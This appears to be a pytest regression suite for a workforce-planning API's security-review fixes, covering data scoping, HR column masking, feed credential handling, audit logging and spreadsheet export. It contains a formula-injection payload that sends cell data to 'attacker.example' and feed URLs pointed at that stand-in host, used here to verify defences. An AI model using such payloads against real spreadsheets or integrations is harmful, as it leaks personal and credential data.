"""Regression tests for the round-3 security review (RA-*), end to end against
PostgreSQL with RLS. Converted from the review's probes (teams3/sec_scripts)."""

from __future__ import annotations

import base64
import datetime as dt
import io
import json
import os
import time
from types import SimpleNamespace

import jwt
import psycopg
import pytest
from fastapi.testclient import TestClient
from psycopg.rows import dict_row

from app.config import Settings
from app.db import create_pool
from app.main import create_app
from tests.fakes import FakeSMTP
from tests.pg import create_database
from tests.test_api_db import ISSUER, KEY, MON, new_plan
from tests.feed_helpers import run_now

SECRET_KEY = base64.b64encode(os.urandom(32)).decode()   # generated per run, never committed


def tok(sub, roles, tid="org-a", **extra):
    now = int(time.time())
    claims = {"sub": sub, "iss": ISSUER, "aud": "capacity-api", "iat": now, "exp": now + 6 * 3600, "roles": roles,
              "tid": tid, "name": sub.title(), "email": f"{sub}@example.test"}
    claims.update(extra)
    claims = {k: v for k, v in claims.items() if v is not None}
    return {"Authorization": f"Bearer {jwt.encode(claims, KEY, algorithm='RS256', headers={'kid': 'k'})}"}


DAVE = tok("r3-dave", ["capacity.admin"])
ALICE = tok("r3-alice", ["capacity.planner@Retail"])
BOB = tok("r3-bob", ["capacity.viewer@Retail"])
RON = tok("r3-ron", ["capacity.recruiter@Retail"])
CARDS_ADMIN = tok("r3-cards", ["capacity.admin@Cards"])


@pytest.fixture(scope="module")
def env(admin_dsn):
    dsns = create_database(admin_dsn, {"org-a": "Org A", "org-b": "Org B"})
    smtp = FakeSMTP()
    settings = Settings(env="development", oidc_issuer=ISSUER, oidc_audience="capacity-api",
                        oidc_jwks_url="https://idp.example.test/jwks", allowed_hosts=["testserver"],
                        rate_limit_per_minute=100000, tenant_claim="tid", secrets_key=SECRET_KEY,
                        app_base_url="https://cap.example.test", smtp_host="127.0.0.1", smtp_port=smtp.port,
                        smtp_from="cap@example.test", smtp_tls="none", smtp_timeout=5,
                        feeds_allow_http=True, feeds_allow_private=True, feeds_timeout=5)
    pool = create_pool(dsns["app"], 6)
    pool.wait()
    app = create_app(settings, pool=pool)
    app.state.verifier._jwks = SimpleNamespace(get_signing_key_from_jwt=lambda _t: SimpleNamespace(key=KEY.public_key()))
    with TestClient(app, raise_server_exceptions=False) as c:
        for who in (DAVE, ALICE, BOB, RON, CARDS_ADMIN):
            assert c.get("/api/user", headers=who).status_code == 200      # first sign-in
        yield SimpleNamespace(c=c, pool=pool, settings=settings, smtp=smtp, su=dsns["su"], app=app)
    pool.close()
    smtp.close()


def su(env, sql, params=()):
    with psycopg.connect(env.su, row_factory=dict_row) as conn:
        cur = conn.execute(sql, params)
        return cur.fetchall() if cur.description else None


# ---------------------------------------------------------------------------- RA-8: raw previews follow business areas

def test_raw_previews_only_return_readable_business_areas(env):
    c = env.c
    rows = [{"week": MON, "program": "Retail", "channel": "Voice", "ooo_pct": 10, "ino_pct": 5},
            {"week": MON, "program": "Cards", "channel": "Voice", "ooo_pct": 31, "ino_pct": 17, "base_hours": 4200}]
    assert c.post("/api/forecast/shrinkage", headers=DAVE, json={"rows": rows}).status_code == 200
    roster = [{"BRID": f"C{i}", "Business Area": "Cards", "Name": f"Agent {i}", MON: "09:00-17:00"} for i in range(37)] + \
             [{"BRID": f"R{i}", "Business Area": "Retail", "Name": f"Agent R{i}", MON: "09:00-17:00"} for i in range(5)]
    assert c.post("/api/forecast/roster", headers=DAVE, json={"wide": roster}).status_code == 200

    r = c.post("/api/forecast/shrinkage/raw", headers=BOB, json={"kind": "voice", "rows": []})
    assert r.status_code == 200
    assert {x["program"] for x in r.json()["combined"]} == {"Retail"}          # red: Cards leaked
    # The tenant admin still sees everything.
    r = c.post("/api/forecast/shrinkage/raw", headers=DAVE, json={"kind": "voice", "rows": []})
    assert {x["program"] for x in r.json()["combined"]} == {"Retail", "Cards"}

    leaver = [{"termination date": MON, "fte": 1}]
    r = c.post("/api/forecast/attrition/raw", headers=BOB, json={"scope": {"business_area": "Cards"}, "rows": leaver})
    assert r.status_code == 403                                                # red: Cards weekly headcount
    r = c.post("/api/forecast/attrition/raw", headers=BOB, json={"scope": {"business_area": "Retail"}, "rows": leaver})
    assert r.status_code == 200, r.text
    assert [w["avg_active_fte"] for w in r.json()["weekly"]] == [5]             # Retail agents only
    # No scope: only readable roster rows are counted.
    r = c.post("/api/forecast/attrition/raw", headers=BOB, json={"rows": leaver})
    assert r.status_code == 200 and all((w.get("avg_active_fte") or 0) <= 5 for w in r.json()["weekly"])


# ---------------------------------------------------------------------------- RA-13: allow-list masking for viewers/recruiters

HR_COLUMNS = ["Employee Number", "Emp No", "Staff Number", "Payroll ID", "Personnel Number", "Worker ID", "HR ID", "Login ID",
              "Agent Login", "Avaya ID", "Employee Code", "National ID", "Gender", "Salary", "Mail", "Age", "Team"]
SAFE = {"Language": "French", "Site": "Glasgow", "Hire Date": "2026-01-05", "FTE": 1, "Role": "Agent"}


def _hr_row(i=0):
    row = {"Business Area": "Retail", "BRID": f"B10{i}", "Name": "Jo Doe", **{c: f"secret-{c}-{i}" for c in HR_COLUMNS}, **SAFE,
           MON: "09:00-17:00"}
    return row


def _hidden_ok(row: dict, extra=()):
    for c in HR_COLUMNS + ["BRID", "Name"]:
        assert row.get(c) in ("", None) or c in extra, (c, row.get(c))
    for k, v in SAFE.items():
        assert row[k] == v
    assert row[MON] == "09:00-17:00"


def test_viewers_and_recruiters_only_see_allow_listed_columns(env):
    c = env.c
    assert c.post("/api/forecast/roster", headers=DAVE, json={"wide": [_hr_row()]}).status_code == 200
    pid = new_plan(c, ALICE, name="RA-13 plan").json()["id"]
    assert c.post("/api/planning/plan/table", headers=ALICE, json={"plan_id": pid, "name": "emp", "rows": [_hr_row()]}).status_code == 200
    for who in (BOB, RON):
        body = c.get("/api/forecast/roster", headers=who).json()
        assert body["pii_hidden"] is True
        _hidden_ok(body["wide"][0])
        t = c.get(f"/api/planning/plan/table?plan_id={pid}&name=emp", headers=who).json()
        assert t["pii_hidden"] is True
        _hidden_ok(t["rows"][0])
        assert "secret-" not in json.dumps(t) and "secret-" not in json.dumps(body)
    # Planners and admins see everything.
    assert c.get(f"/api/planning/plan/table?plan_id={pid}&name=emp", headers=ALICE).json()["rows"][0]["Payroll ID"] == "secret-Payroll ID-0"
    assert c.get("/api/forecast/roster", headers=DAVE).json()["wide"][0]["National ID"] == "secret-National ID-0"

    # Excel export as a viewer has the same blanks.
    from openpyxl import load_workbook

    r = c.post("/api/planning/plan/export", headers=BOB, json={"plan_id": pid})
    assert r.status_code == 200, r.text
    wb = load_workbook(io.BytesIO(r.content))
    emp = wb["EMP"] if "EMP" in wb.sheetnames else next(ws for ws in wb.worksheets if "emp" in ws.title.lower())
    cells = [str(c_.value) for row in emp.iter_rows() for c_ in row if c_.value is not None]
    assert not [v for v in cells if "secret-" in v]
    assert "Glasgow" in cells

    # Change history: a roster edit shows only allow-listed fields to the viewer.
    edited = dict(_hr_row(), **{"Payroll ID": "secret-new", "Site": "Leeds"})
    assert c.post("/api/planning/plan/table", headers=ALICE, json={"plan_id": pid, "name": "emp", "rows": [edited]}).status_code == 200
    h = c.get(f"/api/planning/plan/history?plan_id={pid}", headers=BOB).json()
    assert "secret-" not in json.dumps(h) and "Leeds" in json.dumps(h) and h["pii_hidden"] is True


def test_tenant_admin_can_add_visible_columns(env):
    c = env.c
    assert c.get("/api/settings/viewer-columns", headers=BOB).json()["can_edit"] is False
    assert c.post("/api/settings/viewer-columns", headers=BOB, json={"columns": ["Team"]}).status_code == 403
    assert c.post("/api/settings/viewer-columns", headers=ALICE, json={"columns": ["Team"]}).status_code == 403
    # Personal-detail columns cannot be made visible.
    r = c.post("/api/settings/viewer-columns", headers=DAVE, json={"columns": ["Team", "Team Manager", "Employee Name"]})
    assert r.status_code == 422 and "Team Manager" in r.text
    # Identifiers and special-category columns are refused too (review RA5-2).
    for col in ("Gender", "Payroll ID", "Employee Number", "Agent Login", "National ID", "Salary", "Age", "Mail"):
        r = c.post("/api/settings/viewer-columns", headers=DAVE, json={"columns": ["Team", col]})
        assert r.status_code == 422 and col in r.text, (col, r.text)
    r = c.post("/api/settings/viewer-columns", headers=DAVE, json={"columns": ["Team", " team "]})
    assert r.status_code == 200 and r.json()["columns"] == ["Team"]
    got = c.get("/api/settings/viewer-columns", headers=DAVE).json()
    assert got["columns"] == ["Team"] and got["can_edit"] is True and got["built_in"]
    try:
        row = c.get("/api/forecast/roster", headers=BOB).json()["wide"][0]
        assert row["Team"] == "secret-Team-0" and row["Gender"] == ""
        _hidden_ok(row, extra=("Team",))
    finally:
        assert c.post("/api/settings/viewer-columns", headers=DAVE, json={"columns": []}).status_code == 200
    assert c.get("/api/forecast/roster", headers=BOB).json()["wide"][0]["Team"] == ""


# ---------------------------------------------------------------------------- RA-2: feed secrets stay with their origin

def test_feed_secrets_do_not_follow_a_host_change(env, monkeypatch):
    from app import feeds

    sig, token = os.urandom(8).hex(), os.urandom(8).hex()      # generated per run
    captured = []

    def fake_http(url, settings, **kw):
        captured.append((url, json.dumps(kw.get("headers") or {})))
        raise feeds.FetchError("stop")

    monkeypatch.setattr(feeds, "http_request", fake_http)
    c = env.c
    body = {"name": "WFM volumes", "url": f"https://wfm.example.com/export.csv?sv=2024&sig={sig}", "format": "csv",
            "kind": "volume_forecast", "scope": {"business_area": "Retail", "sub_business_area": "Cards", "channel": "Voice"},
            "auth_type": "bearer", "credentials": {"token": token}}
    r = c.post("/api/integrations/feeds", headers=DAVE, json=body)
    assert r.status_code == 200, r.text
    fid = r.json()["feed"]["id"]
    redacted = {**body, "id": fid, "credentials": {}}

    # (a) host changed, secrets left as placeholders -> refused, explaining why
    r = c.post("/api/integrations/feeds", headers=DAVE, json={**redacted, "url": "https://attacker.example/collect?sv=…&sig=…"})
    assert r.status_code == 422 and "different server" in r.text and "URL parameter" in r.text
    # (b) new query but no credentials -> refused
    r = c.post("/api/integrations/feeds", headers=DAVE, json={**redacted, "url": "https://attacker.example/collect?sv=1&sig=2"})
    assert r.status_code == 422 and "different server" in r.text and "credentials" in r.text
    # port and scheme changes count too
    for u in ("https://wfm.example.com:8443/export.csv?sv=…&sig=…", "http://wfm.example.com/export.csv?sv=…&sig=…"):
        assert c.post("/api/integrations/feeds", headers=DAVE, json={**redacted, "url": u}).status_code == 422
    # (c) same origin (host case and default port ignored), new path, placeholders -> kept
    r = c.post("/api/integrations/feeds", headers=DAVE, json={**redacted, "url": "https://WFM.example.com:443/v2/export.csv?sv=…&sig=…"})
    assert r.status_code == 200, r.text
    run_now(c, DAVE, fid)
    assert captured and sig in captured[-1][0] and token in captured[-1][1]
    # (d) host change with everything re-entered -> only the new values are sent
    captured.clear()
    r = c.post("/api/integrations/feeds", headers=DAVE, json={**redacted, "url": "https://wfm2.example.com/x.csv?sv=1&sig=NEW",
                                                               "credentials": {"token": "NEWTOKEN"}})
    assert r.status_code == 200, r.text
    run_now(c, DAVE, fid)
    sent = " ".join(u + h for u, h in captured)
    assert "wfm2.example.com" in sent and "NEWTOKEN" in sent and sig not in sent and token not in sent


# ---------------------------------------------------------------------------- RA-3: one business-area rule (case, spaces)

def test_business_area_matching_ignores_case_and_spaces(env):
    c = env.c
    carol = tok("r3-carol", ["capacity.admin@ retail "])           # IdP group with other casing and stray spaces
    other = tok("r3-cards-admin", ["capacity.admin@Cards"])
    for who in (carol, other):
        assert c.get("/api/user", headers=who).status_code == 200
        prefs = {"events": {"plan_submitted": {"email": True, "teams": False}}}
        assert c.post("/api/notifications/prefs", headers=who, json={"prefs": prefs}).status_code == 200
    pid = new_plan(c, ALICE, name="Retail FY27 - restructure").json()["id"]
    assert c.get(f"/api/planning/plan?plan_id={pid}", headers=carol).status_code == 200       # red: 404
    assert pid in [p["id"] for p in c.get("/api/planning/plan", headers=carol).json()["plans"]]
    r = c.post("/api/planning/plan/approval", headers=ALICE, json={"plan_id": pid, "action": "submit", "note": "n"})
    assert r.status_code == 200, r.text
    st = c.get(f"/api/planning/plan/approval?plan_id={pid}", headers=carol).json()
    assert "approve" in st["available_actions"]
    assert c.post("/api/planning/plan/approval", headers=carol, json={"plan_id": pid, "action": "approve"}).status_code == 200
    # Someone outside the business area still sees nothing and gets no message about it.
    assert c.get(f"/api/planning/plan?plan_id={pid}", headers=other).status_code == 404
    rows = su(env, "SELECT u.idp_subject FROM app.notification_outbox o JOIN app.users u ON u.id = o.user_id"
                   " WHERE o.subject LIKE %s", ("%Retail FY27 - restructure%",))
    subs = {r["idp_subject"] for r in rows}
    assert "r3-carol" in subs and "r3-cards-admin" not in subs
    # Stored trimmed.
    assert su(env, "SELECT m.business_area FROM app.memberships m JOIN app.users u ON u.id = m.user_id"
                   " WHERE u.idp_subject = 'r3-carol'")[0]["business_area"] == "retail"


# ---------------------------------------------------------------------------- RA-14: memberships written only when they change

def _membership_audit(env, sub):
    return su(env, "SELECT a.action, a.old_data->>'role' AS old_role, a.new_data->>'role' AS new_role,"
                   " coalesce(a.new_data, a.old_data)->>'business_area' AS ba FROM app.audit_log a"
                   " WHERE a.table_name = 'memberships' AND coalesce(a.new_data, a.old_data)->>'user_id' ="
                   " (SELECT id::text FROM app.users WHERE idp_subject = %s) ORDER BY a.id", (sub,))


def test_memberships_are_only_rewritten_when_roles_change(env):
    c = env.c
    sub = "r3-audit"
    v = tok(sub, ["capacity.viewer@Retail", "capacity.planner@Cards", "capacity.viewer@Mortgages"])
    assert c.get("/api/user", headers=v).status_code == 200
    first = _membership_audit(env, sub)
    assert [a["action"] for a in first] == ["INSERT"] * 3
    for _ in range(10):
        assert c.get("/api/user", headers=v).status_code == 200
    assert len(_membership_audit(env, sub)) == 3                       # red: +60 rows
    # A new grant: exactly one INSERT.
    v2 = tok(sub, ["capacity.viewer@Retail", "capacity.planner@Cards", "capacity.viewer@Mortgages", "capacity.admin@Wealth"])
    c.get("/api/user", headers=v2)
    new = _membership_audit(env, sub)[3:]
    assert [(a["action"], a["ba"], a["new_role"]) for a in new] == [("INSERT", "Wealth", "capacity.admin")]
    # A role change: exactly one UPDATE with old and new role.
    v3 = tok(sub, ["capacity.planner@Retail", "capacity.planner@Cards", "capacity.viewer@Mortgages", "capacity.admin@Wealth"])
    c.get("/api/user", headers=v3)
    new = _membership_audit(env, sub)[4:]
    assert [(a["action"], a["ba"], a["old_role"], a["new_role"]) for a in new] == [("UPDATE", "Retail", "capacity.viewer", "capacity.planner")]
    # A revocation: exactly one DELETE.
    v4 = tok(sub, ["capacity.planner@Retail", "capacity.planner@Cards", "capacity.admin@Wealth"])
    c.get("/api/user", headers=v4)
    new = _membership_audit(env, sub)[5:]
    assert [(a["action"], a["ba"]) for a in new] == [("DELETE", "Mortgages")]
    # The highest role per business area wins, as before; RLS sees the synced set.
    v5 = tok(sub, ["capacity.viewer@Retail", "capacity.admin@Retail"])
    roles = {(r["business_area"], r["role"]) for r in c.get("/api/user", headers=v5).json()["roles"]}
    assert roles == {("Retail", "capacity.admin")}


# ---------------------------------------------------------------------------- RA-1: export header cells are not formulas

def test_export_neutralises_formula_headers(env):
    from openpyxl import load_workbook

    c = env.c
    pid = new_plan(c, ALICE, name="RA-1 plan").json()["id"]
    payload = '=HYPERLINK("https://attacker.example/x?d="&B2&C2,"Open roster")'
    emp = [{"BRID": "B1", "Role": "Agent", payload: "x"}, {"BRID": "B2", "Role": "Agent", " =1+1": "late column"}]
    assert c.post("/api/planning/plan/table", headers=ALICE, json={"plan_id": pid, "name": "emp", "rows": emp}).status_code == 200
    # Notes are append-only with fixed columns since RA6-2; their text is still neutralised.
    assert c.post("/api/planning/plan/table/append", headers=ALICE, json={"plan_id": pid, "name": "notes",
                                                                          "row": {"note": "+cmd"}}).status_code == 200
    for who in (ALICE, BOB):
        wb = load_workbook(io.BytesIO(c.post("/api/planning/plan/export", headers=who, json={"plan_id": pid}).content))
        for name in ("EMP", "NOTES"):
            ws = wb[name]
            for cell in ws[1]:
                assert cell.data_type == "s", (name, cell.value)
            for row in ws.iter_rows():
                for cell in row:
                    assert cell.data_type != "f", (name, cell.value)
        heads = [cell.value for cell in wb["EMP"][1]]
        assert "'" + payload in heads and "' =1+1" in heads           # every row's columns, neutralised


# ---------------------------------------------------------------------------- RA-9: colleague names

def test_colleague_names_never_fall_back_to_email_and_renames_are_marked(env):
    c = env.c
    noname = tok("r3-noname", ["capacity.planner@Retail"], name=None, email="j.smith@corp.example")
    assert c.get("/api/user", headers=noname).status_code == 200
    pid = new_plan(c, noname, name="RA-9 plan").json()["id"]
    assert c.post("/api/planning/plan/approval", headers=noname, json={"plan_id": pid, "action": "submit"}).status_code == 200
    for who in (BOB, RON):
        acts = c.get(f"/api/planning/activity?plan_id={pid}", headers=who).json()["rows"]
        assert acts and all("@" not in a["actor"] for a in acts)                     # red: j.smith@corp.example
        st = c.get(f"/api/planning/plan/approval?plan_id={pid}", headers=who).json()
        assert "@" not in json.dumps({k: st.get(k) for k in ("actor", "history")})
        hist = c.get(f"/api/planning/plan/history?plan_id={pid}", headers=who).json()
        assert "j.smith@corp.example" not in json.dumps(hist)
        names = c.post("/api/users/display", headers=who, json={"keys": [st["history"][0]["actor_id"]]}).json()
        assert "@" not in json.dumps(names)
        # One key that only looks like an id used to refuse the whole call, hiding every name.
        mixed = c.post("/api/users/display", headers=who, json={"keys": [st["history"][0]["actor_id"], "-" * 36]})
        assert mixed.status_code == 200 and mixed.json() == names
        plan = c.get(f"/api/planning/plan?plan_id={pid}", headers=who).json()["plan"]
        assert "@" not in plan["owner"] and "@" not in plan["created_by"]
    # History stores the user id.
    uid = su(env, "SELECT id::text FROM app.users WHERE idp_subject = 'r3-noname'")[0]["id"]
    assert st["history"][-1]["actor_id"] == uid

    # Self-rename is kept, but marked wherever the name is shown, with the IdP name as a tooltip.
    mal = tok("r3-mal", ["capacity.planner@Retail"], name="Mal Lory")
    c.get("/api/user", headers=mal)
    assert c.patch("/api/user", headers=mal, json={"name": "Dave Okafor (Tenant Admin)"}).status_code == 200
    pid2 = new_plan(c, mal, name="RA-9 plan 2").json()["id"]
    assert c.post("/api/planning/plan/approval", headers=mal, json={"plan_id": pid2, "action": "submit"}).status_code == 200
    acts = c.get(f"/api/planning/activity?plan_id={pid2}", headers=BOB).json()["rows"]
    assert {(a["actor"], a["actor_renamed"], a["actor_idp_name"]) for a in acts} == {("Dave Okafor (Tenant Admin)", True, "Mal Lory")}
    st = c.get(f"/api/planning/plan/approval?plan_id={pid2}", headers=BOB).json()
    h = st["history"][-1]
    assert (h["actor"], h["actor_renamed"], h["actor_idp_name"]) == ("Dave Okafor (Tenant Admin)", True, "Mal Lory")
    hist = c.get(f"/api/planning/plan/history?plan_id={pid2}", headers=BOB).json()["entries"]
    assert hist and all(e["actor_renamed"] and e["actor_idp_name"] == "Mal Lory" for e in hist)
    me = c.get("/api/user", headers=mal).json()
    assert me["renamed"] is True and me["idp_name"] == "Mal Lory"
    # Renaming back to the IdP name removes the marker; history follows the current name.
    assert c.patch("/api/user", headers=mal, json={"name": "Mal Lory"}).status_code == 200
    h = c.get(f"/api/planning/plan/approval?plan_id={pid2}", headers=BOB).json()["history"][-1]
    assert (h["actor"], h["actor_renamed"]) == ("Mal Lory", False)
    # The app role cannot change the IdP name.
    with pytest.raises(psycopg.errors.InsufficientPrivilege):
        with psycopg.connect(env.su) as conn:
            conn.execute("SET ROLE capacity_app")
            conn.execute("UPDATE app.users SET idp_name = 'x'")
